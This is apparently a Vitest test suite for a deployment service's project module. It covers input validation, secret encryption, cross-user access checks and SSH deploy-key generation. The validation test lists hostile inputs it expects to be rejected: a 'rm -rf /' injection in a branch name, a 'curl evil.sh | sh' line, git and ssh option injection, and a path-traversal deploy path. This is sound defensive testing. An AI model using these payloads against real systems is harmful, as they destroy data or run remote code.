import { EventEmitter } from 'node:events'

import { beforeEach, describe, expect, it, vi } from 'vitest'

import { ProjectPreset } from '@common/constants/deploy.constant'
import { ConflictError, NotFoundError } from '@common/errors'

import HostService from '@modules/hosts/host.service'
import SshService from '@modules/hosts/ssh.service'

import type { Host } from '@entities/host.entity'
import type { Project } from '@entities/project.entity'

import DeployKeyService, { classifyGitLsRemoteError } from './deploy-key.service'
import { CreateProjectBodySchema, UpdateProjectBodySchema } from './dto'
import { PROJECT_PRESETS } from './project.presets'
import ProjectRepository from './project.repository'
import ProjectService from './project.service'

import type { Client } from 'ssh2'

const projectRows = new Map<string, Project>()
let seq = 0

vi.mock('@modules/hosts/host.service', () => ({
  default: { getOwnedHost: vi.fn(), onHostDeleted: vi.fn() }
}))
vi.mock('@modules/hosts/ssh.service', () => ({
  default: { connect: vi.fn() }
}))
vi.mock('@modules/deployments/deploy.runner', () => ({
  default: {
    isProjectRunning: vi.fn(() => false),
    startDeployment: vi.fn(),
    startRollback: vi.fn(),
    cancelForHost: vi.fn()
  }
}))
vi.mock('@modules/deployments/deployment.repository', () => ({
  default: { findLatestByProjectIds: vi.fn(async () => new Map()) }
}))
vi.mock('@modules/deployments/deployment.service', () => ({
  default: { getDeploymentById: vi.fn(), listForProject: vi.fn() }
}))
vi.mock('./project.repository', () => ({
  default: {
    findByIdAndUserId: vi.fn(async (id: string, userId: string) => {
      const p = projectRows.get(id)
      return p && p.userId === userId ? p : null
    }),
    findByUserIdAndName: vi.fn(
      async (userId: string, name: string) =>
        [...projectRows.values()].find((p) => p.userId === userId && p.name === name) ?? null
    ),
    findAllByUserId: vi.fn(async (userId: string) => {
      const entries = [...projectRows.values()].filter((p) => p.userId === userId)
      return [entries, entries.length] as const
    }),
    create: vi.fn(async (data: Partial<Project>) => {
      const id = `proj-${++seq}`
      const now = new Date()
      const created = { id, createdAt: now, updatedAt: now, deletedAt: null, ...data } as Project
      projectRows.set(id, created)
      return created
    }),
    update: vi.fn(async (id: string, userId: string, data: Partial<Project>) => {
      const cur = projectRows.get(id)
      if (cur && cur.userId === userId) {
        projectRows.set(id, { ...cur, ...data, updatedAt: new Date() } as Project)
      }
    }),
    delete: vi.fn(async (id: string, userId: string) => {
      const cur = projectRows.get(id)
      if (cur && cur.userId === userId) projectRows.delete(id)
    })
  }
}))

const HOST_UUID = 'a1b2c3d4-e5f6-4890-abcd-ef1234567890'

const makeHost = (): Host =>
  ({
    id: HOST_UUID,
    userId: 'user-a',
    name: 'prod-vps',
    hostname: '203.0.113.10',
    port: 22,
    hostKeyFingerprint: 'SHA256:trusted'
  }) as Host

describe('ProjectService, DTO validation, Presets & DeployKeyService (D01, D02, D05, D08)', () => {
  beforeEach(() => {
    projectRows.clear()
    seq = 0
    vi.clearAllMocks()
    vi.mocked(HostService.getOwnedHost).mockResolvedValue(makeHost())
  })

  it('exposes all 5 project presets with deterministic default commands (D05)', () => {
    const ids = PROJECT_PRESETS.map((p) => p.id)
    expect(ids).toEqual(['node-pm2', 'docker-compose', 'static-nginx', 'nextjs', 'php-laravel'])
    for (const preset of PROJECT_PRESETS) {
      expect(preset.steps.length).toBeGreaterThanOrEqual(5)
      expect(preset.startCommand.length).toBeGreaterThan(0)
    }
  })

  it('rejects command injection, path traversal, invalid git URLs/branches, and multiline commands (D02)', () => {
    const validBase = {
      name: 'web-app',
      hostId: HOST_UUID,
      repoUrl: 'git@github.com:org/repo.git',
      branch: 'main',
      deployPath: '/var/www/web-app',
      preset: ProjectPreset.NODE_PM2
    }

    expect(CreateProjectBodySchema.safeParse(validBase).success).toBe(true)

    // Path traversal or forbidden system paths
    expect(CreateProjectBodySchema.safeParse({ ...validBase, deployPath: '/var/www/../etc' }).success).toBe(false)
    expect(CreateProjectBodySchema.safeParse({ ...validBase, deployPath: 'relative/path' }).success).toBe(false)
    expect(CreateProjectBodySchema.safeParse({ ...validBase, deployPath: '/etc/nginx' }).success).toBe(false)

    // Disallowed repo URLs
    expect(CreateProjectBodySchema.safeParse({ ...validBase, repoUrl: 'http://github.com/org/repo.git' }).success).toBe(
      false
    )
    expect(CreateProjectBodySchema.safeParse({ ...validBase, repoUrl: 'file:///etc/passwd' }).success).toBe(false)
    expect(
      CreateProjectBodySchema.safeParse({ ...validBase, repoUrl: 'https://user:pass@github.com/org/repo.git' }).success
    ).toBe(false)
    expect(
      CreateProjectBodySchema.safeParse({ ...validBase, repoUrl: 'git@github.com:-oProxyCommand=evil' }).success
    ).toBe(false)

    // Malicious git branch refs
    expect(CreateProjectBodySchema.safeParse({ ...validBase, branch: '--upload-pack=evil' }).success).toBe(false)
    expect(CreateProjectBodySchema.safeParse({ ...validBase, branch: 'main..evil' }).success).toBe(false)
    expect(CreateProjectBodySchema.safeParse({ ...validBase, branch: 'main; rm -rf /' }).success).toBe(false)

    // Multiline build/start commands & invalid env variable names
    expect(
      CreateProjectBodySchema.safeParse({ ...validBase, buildCommand: 'npm run build\ncurl evil.sh | sh' }).success
    ).toBe(false)
    expect(CreateProjectBodySchema.safeParse({ ...validBase, env: { 'bad-key': '1' } }).success).toBe(false)
    expect(UpdateProjectBodySchema.safeParse({ env: { VALID_KEY_1: 'ok' } }).success).toBe(true)
  })

  it('encrypts env and webhookSecret as v1:..., preserves blank env values on PATCH, and blocks IDOR (D02)', async () => {
    const created = await ProjectService.createProject(
      {
        name: 'api-prod',
        hostId: HOST_UUID,
        repoUrl: 'https://github.com/org/api-prod.git',
        branch: 'main',
        deployPath: '/var/www/api-prod',
        preset: ProjectPreset.NODE_PM2,
        healthCheckRetries: 5,
        autoRollback: true,
        keepReleases: 5,
        webhookSecret: 'super-webhook-secret-123',
        env: { DATABASE_URL: 'postgres://secret-db', REDIS_URL: 'redis://secret-redis' }
      },
      'user-a'
    )

    // Duplicate name for same user -> 409
    await expect(
      ProjectService.createProject(
        {
          name: 'api-prod',
          hostId: HOST_UUID,
          repoUrl: 'https://github.com/org/api-prod.git',
          branch: 'main',
          deployPath: '/var/www/api-prod',
          preset: ProjectPreset.NODE_PM2,
          healthCheckRetries: 5,
          autoRollback: true,
          keepReleases: 5
        },
        'user-a'
      )
    ).rejects.toBeInstanceOf(ConflictError)

    const stored = projectRows.get(created.id)!
    expect(stored.encryptedEnv?.startsWith('v1:')).toBe(true)
    expect(stored.webhookSecret?.startsWith('v1:')).toBe(true)

    // API response never contains encryptedEnv, raw env values, or webhookSecret
    const json = JSON.stringify(created)
    expect(json).not.toContain('secret-db')
    expect(json).not.toContain('super-webhook-secret-123')
    expect(json).not.toContain('encryptedEnv')
    expect(created.hasEnv).toBe(true)
    expect(created.envKeys).toEqual(['DATABASE_URL', 'REDIS_URL'])
    expect(created.hasWebhookSecret).toBe(true)

    // PATCH with blank DATABASE_URL keeps old value, updates REDIS_URL, removes nothing
    const updated = await ProjectService.updateProject(created.id, 'user-a', {
      env: { DATABASE_URL: '', PORT: '8080' }
    })
    expect(updated.envKeys).toEqual(['DATABASE_URL', 'PORT', 'REDIS_URL'])

    // IDOR: user-b receives 404
    await expect(ProjectService.getProjectById(created.id, 'user-b')).rejects.toBeInstanceOf(NotFoundError)
    await expect(ProjectService.updateProject(created.id, 'user-b', { branch: 'dev' })).rejects.toBeInstanceOf(
      NotFoundError
    )
    await expect(ProjectService.deleteProject(created.id, 'user-b')).rejects.toBeInstanceOf(NotFoundError)
    expect(ProjectRepository.delete).not.toHaveBeenCalled()
  })

  it('generates ed25519 deploy key on target host returning ONLY public key and classifies git ls-remote errors (D08)', async () => {
    const pubKey = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockPublicKeyOnly shelldeck:app'
    let executedCmd = ''

    vi.mocked(SshService.connect).mockResolvedValue({
      exec: (
        cmd: string,
        cb: (err: Error | null, stream: EventEmitter & { stderr: EventEmitter; close: () => void }) => void
      ) => {
        executedCmd = cmd
        const stream = Object.assign(new EventEmitter(), { stderr: new EventEmitter(), close: () => {} })
        cb(null, stream)
        queueMicrotask(() => {
          stream.emit('data', Buffer.from(`${pubKey}\n`, 'utf8'))
          stream.emit('exit', 0)
          stream.emit('close')
        })
      },
      end: vi.fn()
    } as unknown as Client)

    const created = await ProjectService.createProject(
      {
        name: 'priv-app',
        hostId: HOST_UUID,
        repoUrl: 'git@github.com:org/priv-app.git',
        branch: 'main',
        deployPath: '/var/www/priv-app',
        preset: ProjectPreset.NODE_PM2,
        healthCheckRetries: 5,
        autoRollback: true,
        keepReleases: 5
      },
      'user-a'
    )

    const res = await ProjectService.generateDeployKey(created.id, 'user-a')
    expect(executedCmd).toContain('ssh-keygen -q -t ed25519')
    expect(executedCmd).toContain('.pub')
    expect(res.publicKey).toBe(pubKey)
    expect(res.publicKey).not.toContain('PRIVATE KEY')

    // Verify private-key leak guard if remote output ever contained PRIVATE KEY
    vi.mocked(SshService.connect).mockResolvedValueOnce({
      exec: (
        _cmd: string,
        cb: (err: Error | null, stream: EventEmitter & { stderr: EventEmitter; close: () => void }) => void
      ) => {
        const stream = Object.assign(new EventEmitter(), { stderr: new EventEmitter(), close: () => {} })
        cb(null, stream)
        queueMicrotask(() => {
          stream.emit('data', Buffer.from('-----BEGIN OPENSSH PRIVATE KEY-----\nssh-ed25519 AAAA\n', 'utf8'))
          stream.emit('exit', 0)
          stream.emit('close')
        })
      },
      end: vi.fn()
    } as unknown as Client)

    await expect(DeployKeyService.generateOnHost(projectRows.get(created.id)!, makeHost())).rejects.toThrow()

    expect(classifyGitLsRemoteError('git@github.com: Permission denied (publickey).').code).toBe('PERMISSION_DENIED')
    expect(classifyGitLsRemoteError('ERROR: Repository not found.').code).toBe('REPO_NOT_FOUND')
  })
})
